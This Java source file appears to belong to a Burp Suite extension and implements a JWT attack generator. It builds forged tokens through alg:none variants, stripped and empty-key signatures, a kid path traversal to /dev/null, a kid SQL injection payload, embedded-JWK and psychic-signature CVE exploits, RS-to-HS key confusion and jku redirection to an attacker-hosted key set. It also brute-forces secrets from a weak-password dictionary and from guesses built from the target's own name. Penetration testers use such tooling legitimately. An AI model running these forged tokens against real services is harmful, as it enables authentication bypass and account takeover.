package io.github.begdebekir.burp.jwtforge;

import io.github.begdebekir.burp.common.MiniJson;

import java.math.BigInteger;
import java.nio.charset.StandardCharsets;
import java.security.KeyPair;
import java.security.KeyPairGenerator;
import java.security.MessageDigest;
import java.security.PrivateKey;
import java.security.Signature;
import java.security.interfaces.RSAPublicKey;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/** Pure JWT parsing, signing and attack generation (no Burp dependencies). */
public final class Jwt {
    public static final Pattern PATTERN = Pattern.compile("eyJ[A-Za-z0-9_-]{4,}\\.[A-Za-z0-9_-]{4,}\\.[A-Za-z0-9_-]*");

    public final String raw;
    public final String headerB64;
    public final String payloadB64;
    public final String signatureB64;
    public final String headerJson;
    public final String payloadJson;

    private Jwt(String raw, String h, String p, String s, String hj, String pj) {
        this.raw = raw;
        this.headerB64 = h;
        this.payloadB64 = p;
        this.signatureB64 = s;
        this.headerJson = hj;
        this.payloadJson = pj;
    }

    /** Returns null if the string is not a decodable JWS compact token. */
    public static Jwt parse(String token) {
        if (token == null) return null;
        String[] parts = token.trim().split("\\.", -1);
        if (parts.length != 3) return null;
        try {
            String hj = new String(b64d(parts[0]), StandardCharsets.UTF_8);
            String pj = new String(b64d(parts[1]), StandardCharsets.UTF_8);
            if (MiniJson.asObject(MiniJson.tryParse(hj)) == null) return null;
            return new Jwt(token.trim(), parts[0], parts[1], parts[2], hj, pj);
        } catch (IllegalArgumentException e) {
            return null;
        }
    }

    /** All distinct JWTs in a text, in order of appearance. */
    public static List<Jwt> findAll(String text) {
        List<Jwt> out = new ArrayList<>();
        if (text == null) return out;
        Matcher m = PATTERN.matcher(text);
        List<String> seen = new ArrayList<>();
        while (m.find()) {
            String t = m.group();
            if (seen.contains(t)) continue;
            seen.add(t);
            Jwt j = parse(t);
            if (j != null) out.add(j);
        }
        return out;
    }

    public String alg() {
        Object a = header().get("alg");
        return a == null ? "" : a.toString();
    }

    public Map<String, Object> header() {
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(headerJson));
        return m == null ? new LinkedHashMap<>() : m;
    }

    public Map<String, Object> payload() {
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(payloadJson));
        return m == null ? new LinkedHashMap<>() : m;
    }

    public String signingInput() {
        return headerB64 + "." + payloadB64;
    }

    // ------------------------------------------------------------- encoding

    public static String b64e(byte[] b) {
        return Base64.getUrlEncoder().withoutPadding().encodeToString(b);
    }

    public static String b64e(String s) {
        return b64e(s.getBytes(StandardCharsets.UTF_8));
    }

    public static byte[] b64d(String s) {
        String t = s.replace('+', '-').replace('/', '_').replace("=", "");
        return Base64.getUrlDecoder().decode(t);
    }

    /** Compacts JSON when valid, otherwise keeps the text as typed. */
    public static String compactJson(String json) {
        Object o = MiniJson.tryParse(json);
        return o == null ? json.trim() : MiniJson.compact(o);
    }

    public static String unsigned(String headerJson, String payloadJson) {
        return b64e(compactJson(headerJson)) + "." + b64e(compactJson(payloadJson));
    }

    // -------------------------------------------------------------- signing

    /** HMAC implemented by hand so empty keys (kid=/dev/null attack) work. */
    public static byte[] hmac(String alg, byte[] key, byte[] msg) {
        String h;
        int block;
        switch (alg.toUpperCase()) {
            case "HS384" -> { h = "SHA-384"; block = 128; }
            case "HS512" -> { h = "SHA-512"; block = 128; }
            default -> { h = "SHA-256"; block = 64; }
        }
        try {
            MessageDigest md = MessageDigest.getInstance(h);
            byte[] k = key.length > block ? md.digest(key) : key;
            byte[] k0 = new byte[block];
            System.arraycopy(k, 0, k0, 0, k.length);
            byte[] ipad = new byte[block];
            byte[] opad = new byte[block];
            for (int i = 0; i < block; i++) {
                ipad[i] = (byte) (k0[i] ^ 0x36);
                opad[i] = (byte) (k0[i] ^ 0x5c);
            }
            md.reset();
            md.update(ipad);
            md.update(msg);
            byte[] inner = md.digest();
            md.reset();
            md.update(opad);
            md.update(inner);
            return md.digest();
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    public static String signHmac(String alg, byte[] key, String headerJson, String payloadJson) {
        String hj = withHeader(headerJson, "alg", alg);
        String input = unsigned(hj, payloadJson);
        return input + "." + b64e(hmac(alg, key, input.getBytes(StandardCharsets.UTF_8)));
    }

    public static String signHmac(String alg, String key, String headerJson, String payloadJson) {
        return signHmac(alg, key.getBytes(StandardCharsets.UTF_8), headerJson, payloadJson);
    }

    public static String signRsa(String alg, PrivateKey key, String headerJson, String payloadJson) {
        String javaAlg = switch (alg.toUpperCase()) {
            case "RS384" -> "SHA384withRSA";
            case "RS512" -> "SHA512withRSA";
            default -> "SHA256withRSA";
        };
        try {
            String input = unsigned(headerJson, payloadJson);
            Signature s = Signature.getInstance(javaAlg);
            s.initSign(key);
            s.update(input.getBytes(StandardCharsets.UTF_8));
            return input + "." + b64e(s.sign());
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    /** True if the token's HMAC signature verifies with this secret. */
    public boolean verifiesWith(String secret) {
        String a = alg().toUpperCase();
        if (!a.startsWith("HS")) return false;
        byte[] sig = hmac(a, secret.getBytes(StandardCharsets.UTF_8), signingInput().getBytes(StandardCharsets.UTF_8));
        try {
            return MessageDigest.isEqual(sig, b64d(signatureB64));
        } catch (IllegalArgumentException e) {
            return false;
        }
    }

    /** First secret from the list that verifies, or null. */
    public String crack(Iterable<String> secrets) {
        if (!alg().toUpperCase().startsWith("HS")) return null;
        for (String s : secrets) if (verifiesWith(s)) return s;
        return null;
    }

    // ------------------------------------------------------- JSON tweaking

    /** Sets (or adds) a header/payload field; value may be String, Number, Boolean, Map. */
    public static String withHeader(String json, String key, Object value) {
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(json));
        if (m == null) m = new LinkedHashMap<>();
        Map<String, Object> copy = new LinkedHashMap<>();
        if (!m.containsKey(key) && "alg".equals(key)) copy.put(key, value);
        for (Map.Entry<String, Object> e : m.entrySet()) copy.put(e.getKey(), e.getKey().equals(key) ? value : e.getValue());
        if (!copy.containsKey(key)) copy.put(key, value);
        return MiniJson.compact(copy);
    }

    public static String without(String json, String... keys) {
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(json));
        if (m == null) return json;
        for (String k : keys) m.remove(k);
        return MiniJson.compact(m);
    }

    // -------------------------------------------------------------- attacks

    public record Attack(String id, String name, String token, String description) {}

    private static volatile KeyPair rsa;

    public static synchronized KeyPair rsaKey() {
        if (rsa == null) {
            try {
                KeyPairGenerator g = KeyPairGenerator.getInstance("RSA");
                g.initialize(2048);
                rsa = g.generateKeyPair();
            } catch (Exception e) {
                throw new IllegalStateException(e);
            }
        }
        return rsa;
    }

    public static Map<String, Object> jwk(RSAPublicKey pub, String kid) {
        Map<String, Object> m = new LinkedHashMap<>();
        m.put("kty", "RSA");
        m.put("e", b64e(unsigned(pub.getPublicExponent())));
        m.put("kid", kid);
        m.put("n", b64e(unsigned(pub.getModulus())));
        m.put("use", "sig");
        m.put("alg", "RS256");
        return m;
    }

    /** JWKS document to host at a jku/x5u URL for the jku attack. */
    public static String jwks(String kid) {
        Map<String, Object> doc = new LinkedHashMap<>();
        doc.put("keys", List.of(jwk((RSAPublicKey) rsaKey().getPublic(), kid)));
        return MiniJson.pretty(doc);
    }

    private static byte[] unsigned(BigInteger v) {
        byte[] b = v.toByteArray();
        if (b.length > 1 && b[0] == 0) {
            byte[] t = new byte[b.length - 1];
            System.arraycopy(b, 1, t, 0, t.length);
            return t;
        }
        return b;
    }

    /** Tampered signature: same length, different bytes — the control request. */
    public String invalidSignature() {
        if (signatureB64.isEmpty()) return signingInput() + ".AAAA";
        char[] c = signatureB64.toCharArray();
        for (int i = 0; i < Math.min(6, c.length); i++) c[i] = c[i] == 'A' ? 'B' : 'A';
        return signingInput() + "." + new String(c);
    }

    /** Attacks that need no outside input; used by the scanner and the editor. */
    public List<Attack> automaticAttacks() {
        List<Attack> out = new ArrayList<>();
        for (String none : new String[]{"none", "None", "NONE", "nOnE"}) {
            out.add(new Attack("none-" + none, "alg:" + none,
                    unsigned(withHeader(headerJson, "alg", none), payloadJson) + ".",
                    "Header alg set to '" + none + "' and the signature removed."));
        }
        out.add(new Attack("strip", "Signature stripped", signingInput() + ".",
                "Original header and payload with an empty signature."));
        out.add(new Attack("hs-empty", "HS256 with empty secret",
                signHmac("HS256", new byte[0], headerJson, payloadJson),
                "Token re-signed with HMAC-SHA256 using an empty key."));
        String kidPath = withHeader(headerJson, "kid", "../../../../../../../../dev/null");
        out.add(new Attack("kid-traversal", "kid path traversal (/dev/null)",
                signHmac("HS256", new byte[0], kidPath, payloadJson),
                "kid points to /dev/null; token signed with an empty HMAC key."));
        String kidSql = withHeader(headerJson, "kid", "x' UNION SELECT 'arsenal'-- -");
        out.add(new Attack("kid-sqli", "kid SQL injection",
                signHmac("HS256", "arsenal", kidSql, payloadJson),
                "kid injects a SQL UNION that returns the key 'arsenal'; token signed with it."));
        KeyPair kp = rsaKey();
        String kidName = "arsenal-jwk";
        String jwkHeader = withHeader(withHeader(headerJson, "alg", "RS256"), "jwk", jwk((RSAPublicKey) kp.getPublic(), kidName));
        jwkHeader = withHeader(jwkHeader, "kid", kidName);
        out.add(new Attack("jwk", "Embedded JWK (CVE-2018-0114)",
                signRsa("RS256", kp.getPrivate(), jwkHeader, payloadJson),
                "Attacker RSA public key embedded in the 'jwk' header; token signed with the matching private key."));
        String a = alg().toUpperCase();
        if (a.startsWith("ES")) {
            int len = switch (a) { case "ES384" -> 96; case "ES512" -> 132; default -> 64; };
            out.add(new Attack("psychic", "Psychic signature (CVE-2022-21449)",
                    signingInput() + "." + b64e(new byte[len]),
                    "ECDSA signature with r = s = 0, accepted by unpatched Java 15-18."));
        }
        return out;
    }

    /** Key confusion: sign HS256 with the server's RSA/EC public key as the HMAC secret. */
    public List<Attack> keyConfusion(String publicKeyPem) {
        List<Attack> out = new ArrayList<>();
        if (publicKeyPem == null || publicKeyPem.isBlank()) return out;
        String pem = publicKeyPem.replace("\r\n", "\n").trim();
        String[] variants = {pem + "\n", pem};
        String[] labels = {"PEM with trailing newline", "PEM without trailing newline"};
        for (int i = 0; i < variants.length; i++) {
            out.add(new Attack("confusion-" + i, "Key confusion RS→HS256 (" + labels[i] + ")",
                    signHmac("HS256", variants[i], headerJson, payloadJson),
                    "Token signed with HMAC-SHA256 using the public key (" + labels[i] + ") as the secret."));
        }
        return out;
    }

    /** jku / x5u pointing to an attacker URL that serves jwks(kid). */
    public Attack jku(String url, String headerName) {
        KeyPair kp = rsaKey();
        String h = withHeader(withHeader(withHeader(headerJson, "alg", "RS256"), headerName, url), "kid", "arsenal-jku");
        return new Attack("jku", headerName + " → " + url, signRsa("RS256", kp.getPrivate(), h, payloadJson),
                "Header '" + headerName + "' points to " + url + ". Host the JWKS shown in the editor there.");
    }

    // ------------------------------------------------ public key discovery

    /** Where servers usually publish their signing keys (JWKS) or the OIDC metadata that points to them. */
    public static final List<String> JWKS_PATHS = List.of(
            "/.well-known/jwks.json", "/jwks.json", "/.well-known/openid-configuration", "/.well-known/oauth-authorization-server",
            "/.well-known/keys", "/oauth/jwks", "/oauth2/jwks", "/api/jwks", "/api/keys", "/keys", "/oauth2/v1/keys", "/auth/jwks",
            "/protocol/openid-connect/certs", "/.well-known/jwks");

    /** jwks_uri from an OIDC / OAuth metadata document, or null. */
    public static String jwksUri(String metadataJson) {
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(metadataJson));
        return m != null && m.get("jwks_uri") instanceof String s && !s.isBlank() ? s : null;
    }

    /** RSA public keys of a JWKS document, as PEM ("-----BEGIN PUBLIC KEY-----", X.509 SubjectPublicKeyInfo). */
    public static List<String> pemsFromJwks(String jwksJson) {
        List<String> out = new ArrayList<>();
        Map<String, Object> m = MiniJson.asObject(MiniJson.tryParse(jwksJson));
        List<Object> keys = m == null ? null : MiniJson.asList(m.get("keys"));
        if (keys == null && m != null && m.get("kty") != null) keys = List.of(m);
        if (keys == null) return out;
        for (Object o : keys) {
            Map<String, Object> k = MiniJson.asObject(o);
            if (k == null || !"RSA".equals(k.get("kty")) || !(k.get("n") instanceof String n) || !(k.get("e") instanceof String e)) continue;
            try {
                java.security.spec.RSAPublicKeySpec spec = new java.security.spec.RSAPublicKeySpec(new BigInteger(1, b64d(n)), new BigInteger(1, b64d(e)));
                out.add(pem(java.security.KeyFactory.getInstance("RSA").generatePublic(spec).getEncoded()));
            } catch (Exception ignored) {
                // malformed key: skip
            }
        }
        return out;
    }

    public static String pem(byte[] spki) {
        String b64 = Base64.getMimeEncoder(64, "\n".getBytes(StandardCharsets.US_ASCII)).encodeToString(spki);
        return "-----BEGIN PUBLIC KEY-----\n" + b64 + "\n-----END PUBLIC KEY-----";
    }

    public static final List<String> WEAK_SECRETS = List.of(
            "secret", "password", "123456", "changeme", "jwt", "key", "your-256-bit-secret", "your-384-bit-secret",
            "your-512-bit-secret", "your-secret-key", "secretkey", "supersecret", "s3cr3t", "admin", "test", "default",
            "qwerty", "jwtsecret", "jwt_secret", "JWT_SECRET", "jwt-secret", "jwtkey", "jwt-key", "JWTSecret",
            "secret123", "mysecret", "my_secret", "my-secret", "private", "privatekey", "private_key", "shhhhh",
            "shhhhhhared-secret", "keyboard cat", "hello", "abc123", "letmein", "pass", "token", "api", "apikey",
            "api_key", "app", "application", "development", "dev", "prod", "production", "staging", "node", "express",
            "laravel", "rails", "spring", "hmac", "HS256", "sign", "signature", "verysecret", "topsecret",
            "1234567890", "0123456789", "123", "1234", "12345", "12345678", "123456789", "password123", "Password1",
            "P@ssw0rd", "root", "toor", "guest", "user", "demo", "example", "sample", "foobar", "foo", "bar", "baz",
            "null", "undefined", "true", "false", "", "a", "x", "key1", "secret-key", "secret_key", "SECRET_KEY",
            "SecretKey", "AppSecret", "app_secret", "auth", "authentication", "authorization", "login", "session",
            "session_secret", "cookie", "cookie_secret", "access", "access_token", "refresh", "refresh_token",
            "jsonwebtoken", "tokensecret", "token_secret", "gottacatchemall", "welcome", "welcome1", "iloveyou",
            "monkey", "dragon", "master", "sunshine", "princess", "football", "starwars", "trustno1", "hunter2",
            "changeit", "changeme123", "notasecret", "insecure", "unsafe", "nosecret", "mykey", "mysecretkey",
            "secretpassword", "thisismysecret", "thisisasecret", "super-secret", "super_secret", "supersecretkey",
            "verysecretkey", "defaultsecret", "default_secret", "zxcvbnm", "asdfgh", "Secret", "SECRET", "Password",
            "PASSWORD", "jwt-signing-key", "signing_key", "signingkey", "hmac-secret", "hmac_secret", "secret1",
            "secret!", "secretsecret", "fake", "dummy", "placeholder", "replace-me", "replaceme", "CHANGE_ME",
            "change_me", "ThisIsMySecretKey", "my-32-character-ultra-secure-and-ultra-long-secret",
            "a-string-secret-at-least-256-bits-long");

    private static final java.util.Set<String> NOT_NAMES = java.util.Set.of("www", "api", "app", "auth", "login", "sso", "id", "accounts",
            "account", "com", "net", "org", "io", "co", "uk", "de", "dev", "test", "local", "localhost", "http", "https", "example",
            "cloud", "online", "site", "web", "prod", "stage", "staging", "v1", "v2", "oauth", "oidc", "token", "tokens");
    private static final List<String> SUFFIXES = List.of("", "secret", "-secret", "_secret", ".secret", "jwt", "-jwt", "_jwt",
            "-jwt-secret", "_jwt_secret", "jwtsecret", "-jwt-key", "_jwt_key", "key", "-key", "_key", "-secret-key", "_secret_key",
            "-signing-key", "_signing_key", "-token", "_token", "-auth", "_auth", "-api", "_api", "123", "1234", "12345", "!", "@123",
            "2020", "2021", "2022", "2023", "2024", "2025", "2026", "-dev", "_dev", "-prod", "_prod", "-staging", "-test", "_test");
    private static final List<String> PREFIXES = List.of("", "secret-", "secret_", "jwt-", "jwt_", "my-", "my_", "super-secret-");

    /**
     * Target-aware candidates: words taken from the host name and from the token's own claims (iss, aud, kid, app/client names),
     * combined with the suffixes and prefixes developers use ("acme-jwt-secret", "AcmeSecret2024", "jwt_acme" …).
     */
    public List<String> contextSecrets(String host) {
        java.util.LinkedHashSet<String> words = new java.util.LinkedHashSet<>();
        addWords(words, host);
        Map<String, Object> p = payload();
        for (String k : List.of("iss", "aud", "azp", "client_id", "app", "application", "tenant", "org", "realm", "scope"))
            for (Object v : p.get(k) instanceof List<?> l ? l : java.util.Collections.singletonList(p.get(k)))
                if (v instanceof String sv) addWords(words, sv);
        Object kid = MiniJson.asObject(MiniJson.tryParse(headerJson)) == null ? null : MiniJson.asObject(MiniJson.tryParse(headerJson)).get("kid");
        if (kid instanceof String k && k.length() <= 64) { words.add(k); addWords(words, k); }
        java.util.LinkedHashSet<String> out = new java.util.LinkedHashSet<>();
        for (String w : words) {
            if (w.length() > 40) continue;
            String cap = Character.toUpperCase(w.charAt(0)) + w.substring(1);
            for (String base : List.of(w, cap, w.toUpperCase()))
                for (String pre : PREFIXES)
                    for (String suf : SUFFIXES) {
                        String sfx = base.equals(w) ? suf : base.equals(cap) ? camel(suf) : suf.toUpperCase();
                        out.add(pre + base + sfx);
                        if (out.size() >= 20_000) return new ArrayList<>(out);
                    }
        }
        return new ArrayList<>(out);
    }

    private static String camel(String suf) {
        StringBuilder sb = new StringBuilder();
        boolean up = true;
        for (char c : suf.toCharArray()) {
            if (c == '-' || c == '_' || c == '.') { up = true; continue; }
            sb.append(up ? Character.toUpperCase(c) : c);
            up = false;
        }
        return sb.toString();
    }

    private static void addWords(java.util.Set<String> words, String text) {
        if (text == null) return;
        String t = text.toLowerCase().replaceAll("^[a-z][a-z0-9+.-]*://", "").replaceAll("[:/?#].*$", "");
        String[] labels = t.split("[^a-z0-9]+");
        List<String> kept = new ArrayList<>();
        for (String l : labels) if (l.length() >= 3 && !NOT_NAMES.contains(l) && !l.matches("[0-9]+")) { words.add(l); kept.add(l); }
        if (kept.size() >= 2) { words.add(String.join("-", kept)); words.add(String.join("_", kept)); words.add(String.join("", kept)); }
    }
}
